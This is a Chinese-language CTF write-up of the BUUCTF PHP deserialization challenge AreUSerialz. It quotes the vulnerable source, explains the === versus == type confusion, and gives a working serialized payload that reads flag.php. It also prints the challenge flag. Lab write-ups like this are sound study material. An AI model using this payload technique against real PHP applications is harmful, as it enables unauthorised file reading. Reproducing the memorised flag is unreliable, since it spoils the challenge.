# [网鼎杯 2020 青龙组] AreUSerialz · `===` 与 `==` 之间的缝

- 日期：2026-11-12（连刷 20 题 · 第 17 题）
- 方向：Web / PHP 反序列化 + 类型混淆（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{6749539b-1c3b-4049-b635-1eba751ad830}`

## 信号

```php
function __destruct() {
    if($this->op === "2") $this->op = "1";   // 严格：只认字符串 "2"
    $this->content = "";
    $this->process();
}
public function process() {
    if($this->op == "2") { $res = $this->read(); ... }   // 松散：整数 2 也算
}
function is_valid($s) {   // 逐字节要求 ord 在 32~125
    for($i=0;$i<strlen($s);$i++) if(!(ord($s[$i])>=32 && ord($s[$i])<=125)) return false;
    return true;
}
```

## 假设与排序

- **H1**：`op` 传**整数** 2 → `2 === "2"` 为 false（不被改写）、`2 == "2"` 为 true（命中 read）→ 一箭双雕。
- H2：`op` 传字符串 `" 2"`（带空格）→ `== "2"` 在 PHP 8 为 false，且 PHP 7 也会被 trim 掉，不稳。
- H3：`content` 非空绕过 → `__destruct` 会强制清空，无解。

## 验证

`protected` 属性序列化会带 `\0`，`ord=0` 直接被 `is_valid` 拒（现象：`unserialize` 不执行，页面无任何 Result）。改用 **public 形式**（属性名不带 `\0`）即可：

```
O:11:"FileHandler":3:{s:2:"op";i:2;s:8:"filename";s:8:"flag.php";s:7:"content";N;}
```

响应末尾：`[Result]: <br><?php $flag='CTF2{6749539b-...}';`

## 突破口

同一段 `op` 被两个比较符分别检查：`===` 卡类型、`==` 不卡。**只要让值的类型落在两者之间**（整数 2），就能同时"躲过改写"和"命中分支"。这不是绕过过滤，是利用了**两处判断口径不一致**。

## 陷阱

- 先用 protected 写会一直失败，而失败是**静默的**（`is_valid` 返回 false，`unserialize` 压根没跑），容易误以为 payload 结构错了。
- `filename` 直接写 `flag.php` 即可，不需要 `php://filter`——`read()` 是 `file_get_contents` 后原样 echo，源码会带 `<?php`，被 HTML 解析吃掉一部分，看 `<code>` 后紧跟的那段。
